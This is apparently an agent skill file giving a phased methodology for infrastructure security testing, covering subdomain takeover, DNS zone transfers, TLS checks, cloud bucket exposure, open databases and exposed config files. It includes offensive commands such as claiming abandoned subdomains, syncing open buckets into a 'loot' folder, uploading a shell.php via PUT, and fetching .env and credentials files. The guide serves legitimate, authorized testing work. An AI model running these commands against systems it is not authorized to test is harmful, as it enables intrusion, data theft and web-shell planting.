---
name: infra-security
description: "Infrastructure security testing: subdomain takeover, DNS misconfigurations, TLS/SSL issues, security headers, cloud storage exposure, exposed services, server misconfigurations, and network-level vulnerabilities."
---

# Infrastructure Security Testing

Comprehensive infrastructure security assessment based on real-world findings, cloud security research, and bug bounty reports.

---

## PHASE 1: Subdomain Takeover

### 1.1 Concept

Subdomain takeover occurs when:
1. A subdomain points to a third-party service (CNAME)
2. That service is no longer configured/claimed
3. Attacker can claim the resource and serve content

### 1.2 Vulnerable Services

| Service | CNAME Pattern | Fingerprint |
|---------|--------------|-------------|
| AWS S3 | `*.s3.amazonaws.com` | `NoSuchBucket` |
| AWS CloudFront | `*.cloudfront.net` | `Bad Request` |
| Azure | `*.azurewebsites.net` | `404 Web Site not found` |
| Azure Blob | `*.blob.core.windows.net` | `BlobNotFound` |
| Azure CDN | `*.azureedge.net` | `404` |
| GitHub Pages | `*.github.io` | `404 There isn't a GitHub Pages site` |
| Heroku | `*.herokuapp.com` | `No such app` |
| Shopify | `*.myshopify.com` | `Sorry, this shop is unavailable` |
| Tumblr | `*.tumblr.com` | `There's nothing here` |
| WordPress.com | `*.wordpress.com` | `doesn't exist` |
| Ghost | `*.ghost.io` | `The thing you were looking for` |
| Surge.sh | `*.surge.sh` | `project not found` |
| Bitbucket | `*.bitbucket.io` | `Repository not found` |
| Pantheon | `*.pantheonsite.io` | `404 error unknown site` |
| Readme.io | `*.readme.io` | `Project doesnt exist` |
| Zendesk | `*.zendesk.com` | `Help Center Closed` |
| Fastly | `*.fastly.net` | `Fastly error: unknown domain` |
| Unbounce | `*.unbounce.com` | `The page you were looking for` |
| UserVoice | `*.uservoice.com` | `This UserVoice subdomain` |
| Cargo | `*.cargocollective.com` | `404 Not Found` |
| Feedpress | `*.feedpress.me` | `The feed has not been found` |
| HelpScout | `*.helpscoutdocs.com` | `No settings were found` |
| Helpjuice | `*.helpjuice.com` | `We could not find what you're looking for` |
| Intercom | `*.intercom.help` | `Uh oh. That page doesn't exist` |
| JetBrains | `*.youtrack.cloud` | `is not a registered InCloud YouTrack` |
| Kinsta | `*.kinsta.cloud` | `No Site For Domain` |
| LaunchRock | `*.launchrock.com` | `It looks like you may have taken a wrong turn` |
| Ngrok | `*.ngrok.io` | `Tunnel *.ngrok.io not found` |
| Pingdom | `*.stats.pingdom.com` | `Sorry, couldn't find the status page` |
| SmartJobBoard | `*.smartjobboard.com` | `This job board website is` |
| StatusPage | `*.statuspage.io` | `Status page pushed a DNS` |
| Strikingly | `*.strikinglydns.com` | `page not found` |
| Tictail | `*.tictail.com` | `Building a brand of your own?` |
| Uptimerobot | `*.stats.uptimerobot.com` | `page not found` |
| Webflow | `*.webflow.io` | `The page you are looking for` |
| Worksites | `*.worksites.net` | `Hello! Sorry, but the website` |
| Wufoo | `*.wufoo.com` | `Hmmm....something is not right` |

### 1.3 Detection Process

```bash
# Step 1: Enumerate subdomains
subfinder -d target.com -o subdomains.txt
amass enum -d target.com -o subdomains.txt
assetfinder --subs-only target.com >> subdomains.txt

# Step 2: Check CNAME records
cat subdomains.txt | while read sub; do
  cname=$(dig CNAME +short $sub)
  if [ ! -z "$cname" ]; then
    echo "$sub -> $cname"
  fi
done

# Step 3: Check for takeover fingerprints
nuclei -l subdomains.txt -t takeovers/
subjack -w subdomains.txt -t 100 -timeout 30 -o results.txt
```

### 1.4 Exploitation

```bash
# S3 bucket takeover
aws s3 mb s3://BUCKETNAME --region us-east-1

# GitHub Pages
1. Create repo with subdomain name
2. Add CNAME file with target subdomain
3. Enable GitHub Pages

# Heroku
heroku create APPNAME
heroku domains:add subdomain.target.com

# Azure
az webapp create --name APPNAME --resource-group RGNAME
```

---

## PHASE 2: DNS Security

### 2.1 Zone Transfer (AXFR)

```bash
# Attempt zone transfer
dig axfr @ns1.target.com target.com
host -t axfr target.com ns1.target.com

# Multiple nameservers
for ns in $(dig NS target.com +short); do
  dig axfr @$ns target.com
done
```

### 2.2 DNS Records Analysis

```bash
# All record types
dig target.com ANY
dig target.com A
dig target.com AAAA
dig target.com MX
dig target.com TXT
dig target.com NS
dig target.com CNAME
dig target.com SOA
dig target.com SRV

# SPF/DKIM/DMARC
dig target.com TXT | grep -i spf
dig default._domainkey.target.com TXT
dig _dmarc.target.com TXT
```

### 2.3 SPF Misconfigurations

```bash
# Overly permissive SPF
v=spf1 +all                    # Allows all (bad)
v=spf1 ?all                    # Neutral (weak)
v=spf1 include:_spf.google.com ~all  # Soft fail

# Check for SPF bypass
# Too many DNS lookups (>10)
# Include of compromised domains
```

### 2.4 Dangling DNS Records

```bash
# A record pointing to decommissioned IP
dig A subdomain.target.com
# Check if IP is unassigned/available

# MX record pointing to expired domain
dig MX target.com
# Check if mail domain is available
```

---

## PHASE 3: TLS/SSL Security

### 3.1 Certificate Analysis

```bash
# SSL Labs test
https://www.ssllabs.com/ssltest/analyze.html?d=target.com

# testssl.sh
testssl.sh https://target.com

# OpenSSL
openssl s_client -connect target.com:443 -servername target.com
openssl s_client -connect target.com:443 | openssl x509 -noout -text
```

### 3.2 Common Issues

```bash
# Expired certificate
openssl s_client -connect target.com:443 2>/dev/null | openssl x509 -noout -dates

# Self-signed certificate
openssl s_client -connect target.com:443 2>/dev/null | openssl x509 -noout -issuer

# Weak ciphers
nmap --script ssl-enum-ciphers -p 443 target.com

# SSLv2/SSLv3 enabled
openssl s_client -ssl2 -connect target.com:443
openssl s_client -ssl3 -connect target.com:443

# Heartbleed (CVE-2014-0160)
nmap -p 443 --script ssl-heartbleed target.com

# POODLE (CVE-2014-3566)
nmap -p 443 --script ssl-poodle target.com

# ROBOT (CVE-2017-13099)
# BEAST, CRIME, BREACH
```

### 3.3 Certificate Transparency

```bash
# Find subdomains via CT logs
curl -s "https://crt.sh/?q=%.target.com&output=json" | jq -r '.[].name_value' | sort -u

# Certificate details
curl -s "https://crt.sh/?q=target.com&output=json" | jq '.[] | {issuer, not_before, not_after}'
```

---

## PHASE 4: Security Headers

### 4.1 Header Analysis

```bash
# Check all security headers
curl -sI https://target.com | grep -iE "^(x-|content-security|strict-transport|referrer)"

# Or use securityheaders.com
https://securityheaders.com/?q=target.com
```

### 4.2 Required Headers

| Header | Purpose | Example |
|--------|---------|---------|
| `Strict-Transport-Security` | Force HTTPS | `max-age=31536000; includeSubDomains` |
| `Content-Security-Policy` | Prevent XSS/injection | `default-src 'self'` |
| `X-Frame-Options` | Prevent clickjacking | `DENY` or `SAMEORIGIN` |
| `X-Content-Type-Options` | Prevent MIME sniffing | `nosniff` |
| `X-XSS-Protection` | XSS filter (legacy) | `1; mode=block` |
| `Referrer-Policy` | Control referer | `strict-origin-when-cross-origin` |
| `Permissions-Policy` | Feature control | `geolocation=()` |

### 4.3 Missing Header Impact

```
Missing HSTS: MitM attacks possible
Missing CSP: XSS attacks easier
Missing X-Frame-Options: Clickjacking possible
Missing X-Content-Type-Options: MIME sniffing attacks
```

---

## PHASE 5: Cloud Storage Exposure

### 5.1 AWS S3 Buckets

```bash
# Bucket discovery
# Common naming patterns
target.com
target-backup
target-dev
target-staging
target-prod
target-assets
target-files
target-uploads
target-data

# Check bucket access
aws s3 ls s3://BUCKETNAME --no-sign-request
aws s3 ls s3://BUCKETNAME --profile attacker

# Check bucket policy
aws s3api get-bucket-policy --bucket BUCKETNAME --no-sign-request

# Check bucket ACL
aws s3api get-bucket-acl --bucket BUCKETNAME --no-sign-request

# Download all files
aws s3 sync s3://BUCKETNAME ./loot --no-sign-request
```

### 5.2 Azure Blob Storage

```bash
# Common endpoints
https://ACCOUNT.blob.core.windows.net/CONTAINER/

# Check public access
curl https://ACCOUNT.blob.core.windows.net/CONTAINER?restype=container&comp=list
```

### 5.3 Google Cloud Storage

```bash
# Common endpoints
https://storage.googleapis.com/BUCKET/
https://BUCKET.storage.googleapis.com/

# Check access
curl https://storage.googleapis.com/BUCKET/
gsutil ls gs://BUCKET/
```

### 5.4 Tools for Cloud Enumeration

```bash
# S3Scanner
python3 s3scanner.py -l buckets.txt

# cloud_enum
python3 cloud_enum.py -k target

# GrayhatWarfare
https://buckets.grayhatwarfare.com/
```

---

## PHASE 6: Exposed Services

### 6.1 Port Scanning

```bash
# Top ports
nmap -sV -sC -p- target.com

# Common dangerous ports
21   - FTP
22   - SSH
23   - Telnet
25   - SMTP
53   - DNS
80   - HTTP
110  - POP3
139  - NetBIOS
143  - IMAP
443  - HTTPS
445  - SMB
1433 - MSSQL
1521 - Oracle
3306 - MySQL
3389 - RDP
5432 - PostgreSQL
5900 - VNC
6379 - Redis
8080 - HTTP Proxy
27017 - MongoDB
```

### 6.2 Database Exposure

```bash
# MongoDB (no auth default)
mongo --host target.com
mongosh "mongodb://target.com:27017"

# Redis (no auth default)
redis-cli -h target.com
> KEYS *
> INFO

# Elasticsearch
curl http://target.com:9200/
curl http://target.com:9200/_cat/indices

# MySQL
mysql -h target.com -u root

# PostgreSQL
psql -h target.com -U postgres
```

### 6.3 Admin Panels

```bash
# Common admin paths
/admin
/administrator
/wp-admin
/phpmyadmin
/adminer
/manager
/console
/dashboard
/portal
/cpanel
/webmail
/.env
/server-status
/server-info
```

---

## PHASE 7: Server Misconfigurations

### 7.1 Directory Listing

```bash
# Check for directory listing
curl -s https://target.com/images/
curl -s https://target.com/uploads/
curl -s https://target.com/assets/
curl -s https://target.com/static/
```

### 7.2 Backup Files

```bash
# Common backup extensions
.bak .backup .old .orig .save .swp .tmp
~  .copy .1 .2 _backup _old

# Check for backups
curl -s https://target.com/config.php.bak
curl -s https://target.com/web.config.old
curl -s https://target.com/.htaccess.bak
curl -s https://target.com/database.sql
curl -s https://target.com/backup.zip
curl -s https://target.com/site.tar.gz
```

### 7.3 Source Code Exposure

```bash
# Git exposure
curl -s https://target.com/.git/config
curl -s https://target.com/.git/HEAD

# SVN exposure
curl -s https://target.com/.svn/entries
curl -s https://target.com/.svn/wc.db

# DS_Store (Mac)
curl -s https://target.com/.DS_Store

# IDE files
curl -s https://target.com/.idea/
curl -s https://target.com/.vscode/
```

### 7.4 Environment Files

```bash
curl -s https://target.com/.env
curl -s https://target.com/.env.local
curl -s https://target.com/.env.production
curl -s https://target.com/.env.backup
curl -s https://target.com/config.yml
curl -s https://target.com/secrets.json
curl -s https://target.com/credentials.json
```

### 7.5 Debug/Status Pages

```bash
# Server status
curl -s https://target.com/server-status
curl -s https://target.com/server-info

# PHP info
curl -s https://target.com/phpinfo.php
curl -s https://target.com/info.php
curl -s https://target.com/test.php

# Debug endpoints
curl -s https://target.com/debug
curl -s https://target.com/debug/vars
curl -s https://target.com/actuator
curl -s https://target.com/actuator/health
curl -s https://target.com/actuator/env
```

---

## PHASE 8: HTTP Methods & Verbs

### 8.1 Dangerous Methods

```bash
# Check allowed methods
curl -X OPTIONS -I https://target.com/

# PUT method (file upload)
curl -X PUT -d @shell.php https://target.com/shell.php

# DELETE method
curl -X DELETE https://target.com/file.txt

# TRACE method (XST)
curl -X TRACE https://target.com/
```

### 8.2 Method Bypass

```bash
# If POST is blocked, try:
GET, PUT, PATCH, DELETE, OPTIONS, HEAD
X-HTTP-Method-Override: POST
X-Method-Override: POST
```

---

## Completion Checklist

- [ ] Subdomain takeover checked
- [ ] DNS zone transfer attempted
- [ ] SPF/DKIM/DMARC analyzed
- [ ] TLS/SSL configuration tested
- [ ] Security headers audited
- [ ] Cloud storage enumerated
- [ ] Exposed services discovered
- [ ] Backup/config files searched
- [ ] Source control exposure checked
- [ ] All findings documented with PoC
